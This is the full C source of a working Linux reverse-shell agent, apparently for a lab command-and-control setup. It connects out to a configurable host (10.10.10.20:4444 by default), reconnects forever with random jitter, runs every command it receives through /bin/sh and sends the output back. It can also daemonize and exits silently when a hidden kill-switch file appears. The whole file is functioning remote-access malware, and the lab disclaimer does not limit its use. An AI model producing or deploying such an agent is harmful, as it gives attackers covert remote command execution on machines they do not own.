/*
 * control_t01.c -- Linux reverse-shell agent for the authorized lab C2
 *                  (default target 10.10.10.20:4444, TCP).
 *
 * Build and run only inside an isolated VM / lab network you control.
 *
 * Behaviour:
 *   - connects out to HOST:PORT (default 10.10.10.20:4444), reconnects forever
 *   - heartbeat frame every 30 s while connected
 *   - reconnect delay 2000 ms +/- 500 ms random jitter
 *   - watches /tmp/.kill; if it appears, exits silently with status 0
 *   - executes commands received on the C2 link through /bin/sh -c and
 *     streams stdout/stderr back as DATA frames
 *   - no persistence, no listening socket, no memory injection, no obfuscation
 *
 * Wire protocol (little-endian length field is NOT used; big-endian u32):
 *   [1 byte type][4 byte BE payload length][payload]
 *   'I' INFO    agent -> server, text description of the session
 *   'H' HEARTBEAT both directions, empty payload
 *   'D' DATA    server -> agent command text (agent -> server stdout/stderr chunk)
 *   'R' RESULT  agent -> server, payload "rc=<code>"
 *   'X' EXIT    server -> agent, payload is a reason string ("abort" kills the
 *               currently running command but keeps the session)
 *               agent -> server session cleanup is local; the link close signals it
 *
 * Usage:
 *   ./control_t01 [-t HOST] [-p PORT] [-H heartbeat_ms] [-v] [-d] [--hb-only]
 *   ./control_t01 --self-test
 */

#define _GNU_SOURCE

#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <getopt.h>
#include <netdb.h>
#include <poll.h>
#include <signal.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/file.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#define C01_HOST_DEFAULT       "10.10.10.20"
#define C01_PORT_DEFAULT       4444
#define C01_HB_MS_DEFAULT      30000
#define C01_RECONNECT_MS       2000
#define C01_JITTER_MS          500
#define C01_CONNECT_TIMEOUT_MS 5000
#define C01_KILL_FILE          "/tmp/.kill"
#define C01_LOCK_FILE          "/tmp/.control_t01.lock"
#define C01_CMDLOG_ENABLE      "/tmp/.control_t01-log"
#define C01_CMDLOG_FILE        "/tmp/.control_t01-cmd.log"
#define C01_MAX_FRAME          65536u
#define C01_MAX_QUEUE          16
#define C01_OUT_CHUNK          4096
#define C01_POLL_SLICE_MS      250

enum {
    C01_FRAME_INFO      = 'I',
    C01_FRAME_DATA      = 'D',
    C01_FRAME_HEARTBEAT = 'H',
    C01_FRAME_RESULT    = 'R',
    C01_FRAME_EXIT      = 'X'
};

enum { SESSION_DOWN = 0, SESSION_EXIT = 1 };

static volatile sig_atomic_t g_stop = 0;
static unsigned g_rng = 1u;
static int g_verbose = 0;

/* ------------------------------------------------------------------ utils */

static void vlog(const char *fmt, ...)
{
    va_list ap;

    if (!g_verbose)
        return;
    va_start(ap, fmt);
    fputs("[control_t01] ", stderr);
    vfprintf(stderr, fmt, ap);
    fputc('\n', stderr);
    va_end(ap);
}

static int64_t now_ms(void)
{
    struct timespec ts;

    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (int64_t)ts.tv_sec * 1000 + ts.tv_nsec / 1000000;
}

static void rng_seed(unsigned seed)
{
    g_rng = seed ? seed : 1u;
}

/* Uniform offset in [-C01_JITTER_MS, +C01_JITTER_MS]. */
static int jitter_ms(void)
{
    int span = 2 * C01_JITTER_MS + 1;

    return (int)(rand_r(&g_rng) % (unsigned)span) - C01_JITTER_MS;
}

static int reconnect_delay_ms(void)
{
    int delay = C01_RECONNECT_MS + jitter_ms();

    return delay < 100 ? 100 : delay;
}

static void on_stop_signal(int signo)
{
    (void)signo;
    g_stop = 1;
}

static void install_signals(void)
{
    struct sigaction sa;

    memset(&sa, 0, sizeof sa);
    sa.sa_handler = on_stop_signal;
    sigemptyset(&sa.sa_mask);
    sigaction(SIGINT, &sa, NULL);
    sigaction(SIGTERM, &sa, NULL);
    sigaction(SIGHUP, &sa, NULL);
    signal(SIGPIPE, SIG_IGN);
}

static int kill_switch_present(const char *path)
{
    return access(path, F_OK) == 0;
}

static void sleep_ms_chunk(int ms)
{
    struct timespec ts;

    if (ms <= 0)
        return;
    ts.tv_sec = ms / 1000;
    ts.tv_nsec = (long)(ms % 1000) * 1000000L;
    while (nanosleep(&ts, &ts) < 0 && errno == EINTR)
        ;
}

static void sleep_ms_interruptible(int ms)
{
    int64_t deadline = now_ms() + ms;

    while (!g_stop && now_ms() < deadline) {
        int64_t remain = deadline - now_ms();

        if (remain <= 0)
            break;
        if (kill_switch_present(C01_KILL_FILE))
            break;
        sleep_ms_chunk(remain > C01_POLL_SLICE_MS ? C01_POLL_SLICE_MS
                                                  : (int)remain);
    }
}

/* Returns fd on success, -2 when another instance holds the lock. */
static int acquire_single_instance(const char *path)
{
    int fd = open(path, O_CREAT | O_RDWR | O_CLOEXEC, 0600);

    if (fd < 0)
        return -1;
    if (flock(fd, LOCK_EX | LOCK_NB) < 0) {
        close(fd);
        return -2;
    }
    return fd;
}

/* ------------------------------------------------------------- byte order */

static uint32_t rd_be32(const unsigned char *p)
{
    return ((uint32_t)p[0] << 24) | ((uint32_t)p[1] << 16) |
           ((uint32_t)p[2] << 8) | (uint32_t)p[3];
}

static void wr_be32(unsigned char *p, uint32_t v)
{
    p[0] = (unsigned char)(v >> 24);
    p[1] = (unsigned char)(v >> 16);
    p[2] = (unsigned char)(v >> 8);
    p[3] = (unsigned char)v;
}

/* -------------------------------------------------------------- framing */

static int frame_encode(unsigned char type, const void *data, uint32_t len,
                        unsigned char **out, size_t *outlen)
{
    unsigned char *buf;

    if (len > C01_MAX_FRAME)
        return -1;
    buf = malloc((size_t)len + 5);
    if (!buf)
        return -1;
    buf[0] = type;
    wr_be32(buf + 1, len);
    if (len)
        memcpy(buf + 5, data, len);
    *out = buf;
    *outlen = (size_t)len + 5;
    return 0;
}

struct frame_parser {
    unsigned char hdr[5];
    int hdr_have;
    int in_payload;
    unsigned char *payload;
    uint32_t pay_len;
    uint32_t pay_have;
};

static void parser_init(struct frame_parser *p)
{
    memset(p, 0, sizeof *p);
}

static void parser_free(struct frame_parser *p)
{
    free(p->payload);
    p->payload = NULL;
    parser_init(p);
}

/*
 * Feed one byte.
 * Returns 0 = need more, 1 = frame complete (ownership of *payload moves to
 * caller, who must free it), -1 = protocol error.
 */
static int parser_push(struct frame_parser *p, unsigned char b,
                       unsigned char *type, unsigned char **payload,
                       uint32_t *plen)
{
    if (!p->in_payload) {
        p->hdr[p->hdr_have++] = b;
        if (p->hdr_have < 5)
            return 0;
        if (rd_be32(p->hdr + 1) > C01_MAX_FRAME)
            return -1;
        p->pay_len = rd_be32(p->hdr + 1);
        p->pay_have = 0;
        p->in_payload = 1;
        if (p->pay_len == 0) {
            *type = p->hdr[0];
            *payload = NULL;
            *plen = 0;
            parser_init(p);
            return 1;
        }
        p->payload = malloc((size_t)p->pay_len + 1);
        if (!p->payload)
            return -1;
        p->payload[p->pay_len] = '\0'; /* callers may treat payload as C string */
        return 0;
    }

    p->payload[p->pay_have++] = b;
    if (p->pay_have < p->pay_len)
        return 0;

    *type = p->hdr[0];
    *payload = p->payload;
    *plen = p->pay_len;
    p->payload = NULL;
    parser_init(p);
    return 1;
}

static int send_all(int fd, const void *data, size_t len)
{
    const unsigned char *p = data;

    while (len) {
        ssize_t n = send(fd, p, len, 0);

        if (n < 0) {
            if (errno == EINTR && !g_stop)
                continue;
            return -1;
        }
        if (n == 0)
            return -1;
        p += n;
        len -= (size_t)n;
    }
    return 0;
}

static int send_frame(int fd, unsigned char type, const void *data, uint32_t len)
{
    unsigned char *buf = NULL;
    size_t buflen = 0;
    int rc;

    if (frame_encode(type, data, len, &buf, &buflen) < 0)
        return -1;
    rc = send_all(fd, buf, buflen);
    free(buf);
    return rc;
}

/* --------------------------------------------------------------- network */

static int tcp_connect(const char *host, int port, int timeout_ms)
{
    struct addrinfo hints;
    struct addrinfo *res = NULL;
    struct addrinfo *rp;
    char portstr[16];
    int gai;
    int fd = -1;

    memset(&hints, 0, sizeof hints);
    hints.ai_family = AF_UNSPEC;
    hints.ai_socktype = SOCK_STREAM;
    snprintf(portstr, sizeof portstr, "%d", port);
    gai = getaddrinfo(host, portstr, &hints, &res);
    if (gai != 0) {
        vlog("getaddrinfo(%s:%s): %s", host, portstr, gai_strerror(gai));
        return -1;
    }

    for (rp = res; rp; rp = rp->ai_next) {
        int flags, rc;
        struct pollfd pfd;

        fd = socket(rp->ai_family, rp->ai_socktype | SOCK_CLOEXEC, rp->ai_protocol);
        if (fd < 0)
            continue;
        flags = fcntl(fd, F_GETFL, 0);
        if (flags < 0 || fcntl(fd, F_SETFL, flags | O_NONBLOCK) < 0) {
            close(fd);
            fd = -1;
            continue;
        }
        rc = connect(fd, rp->ai_addr, rp->ai_addrlen);
        if (rc == 0) {
            fcntl(fd, F_SETFL, flags);
            break;
        }
        if (errno != EINPROGRESS) {
            close(fd);
            fd = -1;
            continue;
        }
        pfd.fd = fd;
        pfd.events = POLLOUT;
        pfd.revents = 0;
        rc = poll(&pfd, 1, timeout_ms);
        if (rc > 0) {
            int soerr = 0;
            socklen_t sl = sizeof soerr;

            if (getsockopt(fd, SOL_SOCKET, SO_ERROR, &soerr, &sl) == 0 && soerr == 0) {
                fcntl(fd, F_SETFL, flags);
                break;
            }
        }
        close(fd);
        fd = -1;
    }
    freeaddrinfo(res);
    if (fd < 0)
        return -1;

    {
        struct timeval tv;

        tv.tv_sec = 5;
        tv.tv_usec = 0;
        setsockopt(fd, SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof tv);
        setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof tv);
    }
    return fd;
}

/* ----------------------------------------------------------------- child */

static pid_t spawn_cmd(const char *cmd, int *out_fd)
{
    int p[2];
    pid_t pid;

    if (pipe(p) < 0)
        return -1;
    pid = fork();
    if (pid < 0) {
        close(p[0]);
        close(p[1]);
        return -1;
    }
    if (pid == 0) {
        int devnull;

        signal(SIGPIPE, SIG_DFL);
        setpgid(0, 0); /* own process group so "abort" can kill the whole tree */
        devnull = open("/dev/null", O_RDONLY);
        if (devnull >= 0) {
            dup2(devnull, STDIN_FILENO);
            close(devnull);
        }
        dup2(p[1], STDOUT_FILENO);
        dup2(p[1], STDERR_FILENO);
        close(p[0]);
        close(p[1]);
        execl("/bin/sh", "sh", "-c", cmd, (char *)NULL);
        _exit(127);
    }
    close(p[1]);
    setpgid(pid, pid);
    *out_fd = p[0];
    return pid;
}

/* Called once the child's stdout/stderr pipe hit EOF. */
static int reap_child(pid_t pid)
{
    int st = 0;
    int i;

    for (i = 0; i < 20; i++) {
        pid_t r = waitpid(pid, &st, WNOHANG);

        if (r == pid) {
            if (WIFEXITED(st))
                return WEXITSTATUS(st);
            if (WIFSIGNALED(st))
                return 128 + WTERMSIG(st);
            return -1;
        }
        {
            struct timespec ts = {0, 50 * 1000 * 1000};

            nanosleep(&ts, NULL);
        }
    }
    return -1;
}

static void cmdlog_write(const char *cmd)
{
    FILE *f;
    time_t t;
    struct tm tm;

    if (access(C01_CMDLOG_ENABLE, F_OK) != 0)
        return;
    f = fopen(C01_CMDLOG_FILE, "a");
    if (!f)
        return;
    t = time(NULL);
    localtime_r(&t, &tm);
    fprintf(f, "%04d-%02d-%02dT%02d:%02d:%02d cmd=%s\n",
            tm.tm_year + 1900, tm.tm_mon + 1, tm.tm_mday,
            tm.tm_hour, tm.tm_min, tm.tm_sec, cmd);
    fclose(f);
}

/* --------------------------------------------------------------- session */

static int session_run(int sock, int hb_ms, int hb_only)
{
    struct frame_parser parser;
    char *queue[C01_MAX_QUEUE];
    int qhead = 0;
    int qtail = 0;
    int qcount = 0;
    pid_t child = -1;
    int child_fd = -1;
    int64_t next_hb;
    int ret = SESSION_DOWN;
    int i;

    parser_init(&parser);
    next_hb = now_ms() + hb_ms;

    if (!hb_only) {
        char info[160];

        snprintf(info, sizeof info, "control_t01 ready pid=%d hb=%dms",
                 (int)getpid(), hb_ms);
        if (send_frame(sock, C01_FRAME_INFO, info, (uint32_t)strlen(info)) < 0)
            goto done;
    }

    while (!g_stop) {
        struct pollfd pfds[2];
        int nfds = 0;
        int child_idx = -1;
        int64_t now;
        int timeout;
        int pr;

        if (kill_switch_present(C01_KILL_FILE)) {
            vlog("kill switch file %s present, exiting", C01_KILL_FILE);
            ret = SESSION_EXIT;
            goto done;
        }

        if (child < 0 && qcount > 0) {
            char *cmd = queue[qhead];

            qhead = (qhead + 1) % C01_MAX_QUEUE;
            qcount--;
            child = spawn_cmd(cmd, &child_fd);
            free(cmd);
            if (child < 0) {
                child_fd = -1;
                send_frame(sock, C01_FRAME_DATA, "spawn failed", 12);
                continue;
            }
        }

        pfds[nfds].fd = sock;
        pfds[nfds].events = POLLIN;
        pfds[nfds].revents = 0;
        nfds++;
        if (child_fd >= 0) {
            child_idx = nfds;
            pfds[nfds].fd = child_fd;
            pfds[nfds].events = POLLIN;
            pfds[nfds].revents = 0;
            nfds++;
        }

        now = now_ms();
        timeout = (int)(next_hb - now);
        if (timeout < 0)
            timeout = 0;
        if (timeout > C01_POLL_SLICE_MS)
            timeout = C01_POLL_SLICE_MS;

        pr = poll(pfds, (nfds_t)nfds, timeout);
        if (pr < 0) {
            if (errno == EINTR)
                continue;
            vlog("poll failed: %s", strerror(errno));
            break;
        }

        if (pfds[0].revents & POLLIN) {
            unsigned char buf[1024];
            ssize_t n = recv(sock, buf, sizeof buf, 0);
            ssize_t bi;

            if (n < 0 && errno == EINTR)
                continue;
            if (n <= 0) {
                vlog("link down (recv=%zd)", n);
                break;
            }
            for (bi = 0; bi < n; bi++) {
                unsigned char type = 0;
                unsigned char *payload = NULL;
                uint32_t plen = 0;
                int r = parser_push(&parser, buf[bi], &type, &payload, &plen);

                if (r < 0) {
                    vlog("protocol error: frame too large");
                    parser_free(&parser);
                    goto done;
                }
                if (r == 0)
                    continue;

                if (type == C01_FRAME_EXIT) {
                    char reason[64];

                    snprintf(reason, sizeof reason, "%s",
                             payload ? (char *)payload : "");
                    free(payload);
                    /* Trailing NUL terminator from our own encoder, or a
                     * stray non-printable byte from a peer that appended
                     * padding, must not defeat the abort comparison. */
                    {
                        char *p;

                        for (p = reason; *p; p++) {
                            if ((unsigned char)*p < 0x20) {
                                *p = '\0';
                                break;
                            }
                        }
                    }
                    if (strcmp(reason, "abort") == 0 && child > 0) {
                        kill(-child, SIGKILL);
                        {
                            int st = 0;

                            waitpid(child, &st, 0);
                        }
                        close(child_fd);
                        child_fd = -1;
                        child = -1;
                        send_frame(sock, C01_FRAME_RESULT, "rc=137", 6);
                        vlog("current command aborted by operator");
                        continue;
                    }
                    vlog("exit frame received (%s), closing", reason);
                    ret = SESSION_EXIT;
                    goto done;
                }

                if (type == C01_FRAME_DATA) {
                    if (!payload || plen == 0) {
                        free(payload);
                        continue;
                    }
                    if (hb_only) {
                        vlog("command ignored in hb-only mode");
                        free(payload);
                        continue;
                    }
                    if (qcount == C01_MAX_QUEUE) {
                        send_frame(sock, C01_FRAME_DATA,
                                   "queue full, command rejected", 28);
                        free(payload);
                        continue;
                    }
                    {
                        char *cmd = strndup((char *)payload, plen);

                        free(payload);
                        if (!cmd)
                            continue;
                        cmdlog_write(cmd);
                        queue[qtail] = cmd;
                        qtail = (qtail + 1) % C01_MAX_QUEUE;
                        qcount++;
                        vlog("command queued: %s", cmd);
                    }
                    continue;
                }

                if (type == C01_FRAME_HEARTBEAT) {
                    free(payload);
                    vlog("heartbeat received");
                    continue;
                }

                free(payload); /* unknown frame type: ignore */
            }
        }

        if (pfds[0].revents & (POLLERR | POLLHUP | POLLNVAL)) {
            vlog("socket error/hangup");
            break;
        }

        if (child_idx >= 0 &&
            (pfds[child_idx].revents & (POLLIN | POLLHUP | POLLERR))) {
            unsigned char out[C01_OUT_CHUNK];
            ssize_t n = read(child_fd, out, sizeof out);

            if (n > 0) {
                if (send_frame(sock, C01_FRAME_DATA, out, (uint32_t)n) < 0)
                    break;
            } else if (n == 0 || (errno != EINTR && errno != EAGAIN)) {
                int rc = reap_child(child);
                char msg[32];

                close(child_fd);
                child_fd = -1;
                child = -1;
                snprintf(msg, sizeof msg, "rc=%d", rc);
                if (send_frame(sock, C01_FRAME_RESULT, msg, (uint32_t)strlen(msg)) < 0)
                    break;
                vlog("command finished %s", msg);
            }
        }

        now = now_ms();
        if (now >= next_hb) {
            if (send_frame(sock, C01_FRAME_HEARTBEAT, NULL, 0) < 0) {
                vlog("heartbeat send failed");
                break;
            }
            vlog("heartbeat sent");
            next_hb += hb_ms;
            if (next_hb <= now)
                next_hb = now + hb_ms;
        }
    }

done:
    if (child > 0) {
        kill(-child, SIGKILL);
        waitpid(child, NULL, 0);
    }
    if (child_fd >= 0)
        close(child_fd);
    for (i = 0; i < qcount; i++)
        free(queue[(qhead + i) % C01_MAX_QUEUE]);
    parser_free(&parser);
    return ret;
}

/* -------------------------------------------------------------- selftest */

static int selftest_feed(const unsigned char *buf, size_t len,
                         unsigned char want_type, const void *want_data,
                         size_t want_len)
{
    struct frame_parser p;
    size_t i;
    int complete = 0;
    int ok = 1;

    parser_init(&p);
    for (i = 0; i < len; i++) {
        unsigned char type = 0;
        unsigned char *payload = NULL;
        uint32_t plen = 0;
        int r = parser_push(&p, buf[i], &type, &payload, &plen);
        if (r < 0) {
            ok = 0;
            break;
        }
        if (r == 0)
            continue;
        if (i + 1 != len || complete) {
            ok = 0;
            free(payload);
            break;
        }
        complete = 1;
        if (type != want_type || plen != want_len ||
            (want_len && memcmp(payload, want_data, want_len) != 0))
            ok = 0;
        free(payload);
    }
    parser_free(&p);
    return ok && complete;
}

static int self_test(void)
{
    const char *probe = "id; uname -a";
    int passes = 0;
    int fails = 0;
    int i;
    int minj = 1000;
    int maxj = -1000;
    unsigned char *frame = NULL;
    size_t flen = 0;

#define CHECK(cond, name)                                                      \
    do {                                                                       \
        if (cond) {                                                            \
            printf("  ok   %s\n", name);                                       \
            passes++;                                                          \
        } else {                                                               \
            printf("  FAIL %s\n", name);                                       \
            fails++;                                                           \
        }                                                                      \
    } while (0)

    printf("[control_t01] selftest\n");

    rng_seed(0xC01u);
    for (i = 0; i < 4000; i++) {
        int j = jitter_ms();

        if (j < minj)
            minj = j;
        if (j > maxj)
            maxj = j;
        if (j < -C01_JITTER_MS || j > C01_JITTER_MS) {
            fails++;
            printf("  FAIL jitter out of range: %d\n", j);
            break;
        }
    }
    CHECK(minj >= -C01_JITTER_MS && maxj <= C01_JITTER_MS && minj <= -450 &&
              maxj >= 450,
          "jitter stays in +/-500 ms and covers the range");

    {
        int minr = 100000;
        int maxr = -1;

        for (i = 0; i < 4000; i++) {
            int d = reconnect_delay_ms();

            if (d < minr)
                minr = d;
            if (d > maxr)
                maxr = d;
        }
        CHECK(minr >= 1500 && maxr <= 2500 && minr <= 1600 && maxr >= 2400,
              "reconnect delay = 2000 ms +/- jitter (1500..2500)");
    }

    if (frame_encode(C01_FRAME_DATA, probe, (uint32_t)strlen(probe),
                     &frame, &flen) == 0) {
        CHECK(selftest_feed(frame, flen, C01_FRAME_DATA, probe, strlen(probe)),
              "frame round-trip byte-at-a-time");
        free(frame);
    } else {
        CHECK(0, "frame encode");
    }

    {
        unsigned char big[8] = {C01_FRAME_DATA, 0x00, 0x01, 0x00, 0x01,
                                0, 0, 0};

        CHECK(frame_encode(C01_FRAME_DATA, big, 65537, &frame, &flen) < 0,
              "encode rejects payload > 65536");        {
            struct frame_parser p;
            int r = 0;
            unsigned char type = 0;
            unsigned char *payload = NULL;
            uint32_t plen = 0;

            parser_init(&p);
            for (i = 0; i < 5; i++)
                r = parser_push(&p, big[i], &type, &payload, &plen);
            parser_free(&p);
            CHECK(r < 0, "parser rejects length header > 65536");
        }
    }

    {
        const char *kf = "/tmp/.control_t01.selftest.kill";
        FILE *f;

        unlink(kf);
        CHECK(kill_switch_present(kf) == 0, "kill switch absent -> false");
        f = fopen(kf, "w");
        if (f)
            fclose(f);
        CHECK(kill_switch_present(kf) == 1, "kill switch file present -> true");
        unlink(kf);
    }

#undef CHECK

    printf("SELFTEST %s (%d/%d)\n", fails ? "FAIL" : "PASS", passes,
           passes + fails);
    return fails ? 1 : 0;
}

/* ------------------------------------------------------------------- main */

static int daemonize(void)
{
    pid_t pid;
    int devnull;

    pid = fork();
    if (pid < 0)
        return -1;
    if (pid > 0)
        _exit(0);
    if (setsid() < 0)
        return -1;
    pid = fork();
    if (pid < 0)
        return -1;
    if (pid > 0)
        _exit(0);
    if (chdir("/") < 0)
        return -1;
    umask(022);
    devnull = open("/dev/null", O_RDWR);
    if (devnull >= 0) {
        dup2(devnull, STDIN_FILENO);
        dup2(devnull, STDOUT_FILENO);
        dup2(devnull, STDERR_FILENO);
        if (devnull > 2)
            close(devnull);
    }
    return 0;
}

static void usage(FILE *out)
{
    fprintf(out,
            "control_t01 -- lab reverse-shell agent (isolated VM only)\n"
            "usage: control_t01 [options]\n"
            "  -t HOST     target host (default %s)\n"
            "  -p PORT     target port (default %d)\n"
            "  -H MS       heartbeat interval in ms (default %d)\n"
            "  -d          daemonize (double fork)\n"
            "  -v          verbose status on stderr\n"
            "  --hb-only   send heartbeats only, never execute commands\n"
            "  --self-test run built-in checks and exit\n"
            "  -h          this help\n",
            C01_HOST_DEFAULT, C01_PORT_DEFAULT, C01_HB_MS_DEFAULT);
}

int main(int argc, char **argv)
{
    const char *host = C01_HOST_DEFAULT;
    int port = C01_PORT_DEFAULT;
    int hb_ms = C01_HB_MS_DEFAULT;
    int hb_user_set = 0;
    int do_daemon = 0;
    int hb_only = 0;
    int lockfd = -1;
    int c;
    static const struct option lopts[] = {
        {"hb-only", no_argument, NULL, 1000},
        {"self-test", no_argument, NULL, 1001},
        {"help", no_argument, NULL, 'h'},
        {NULL, 0, NULL, 0}
    };

    while ((c = getopt_long(argc, argv, "t:p:H:dqvh", lopts, NULL)) != -1) {
        switch (c) {
        case 't':
            host = optarg;
            break;
        case 'p':
            port = atoi(optarg);
            break;
        case 'H':
            hb_ms = atoi(optarg);
            hb_user_set = 1;
            break;
        case 'd':
            do_daemon = 1;
            break;
        case 'q':
            g_verbose = 0;
            break;
        case 'v':
            g_verbose++;
            break;
        case 1000:
            hb_only = 1;
            break;
        case 1001:
            return self_test();
        case 'h':
            usage(stdout);
            return 0;
        default:
            usage(stderr);
            return 2;
        }
    }

    if (port <= 0 || port > 65535 || hb_ms <= 0) {
        fprintf(stderr, "invalid port/heartbeat\n");
        return 2;
    }
    if (hb_ms < 100)
        hb_ms = 100;
    if (hb_only && !hb_user_set)
        hb_ms = 500; /* stripped link: heartbeat-only cadence */

    rng_seed((unsigned)(time(NULL) ^ ((unsigned)getpid() << 16)));
    install_signals();

    if (do_daemon) {
        if (daemonize() < 0)
            return 1;
        g_verbose = 0;
    }

    if (kill_switch_present(C01_KILL_FILE)) {
        vlog("kill switch file present at start, exiting quietly");
        return 0;
    }

    lockfd = acquire_single_instance(C01_LOCK_FILE);
    if (lockfd == -2) {
        vlog("another control_t01 instance is already running, exiting");
        return 0;
    }

    while (!g_stop) {
        int fd;
        int delay;

        if (kill_switch_present(C01_KILL_FILE)) {
            vlog("kill switch file present, exiting quietly");
            break;
        }

        fd = tcp_connect(host, port, C01_CONNECT_TIMEOUT_MS);
        if (fd < 0) {
            delay = reconnect_delay_ms();
            vlog("connect to %s:%d failed, retry in %d ms", host, port, delay);
            sleep_ms_interruptible(delay);
            continue;
        }

        vlog("connected to %s:%d", host, port);
        {
            int r = session_run(fd, hb_ms, hb_only);

            close(fd);
            if (r == SESSION_EXIT) {
                vlog("clean exit requested by server");
                break;
            }
        }

        delay = reconnect_delay_ms();
        vlog("link down, reconnecting in %d ms", delay);
        sleep_ms_interruptible(delay);
    }

    if (lockfd >= 0) {
        unlink(C01_LOCK_FILE);
        close(lockfd);
    }
    vlog("agent stopped");
    return 0;
}
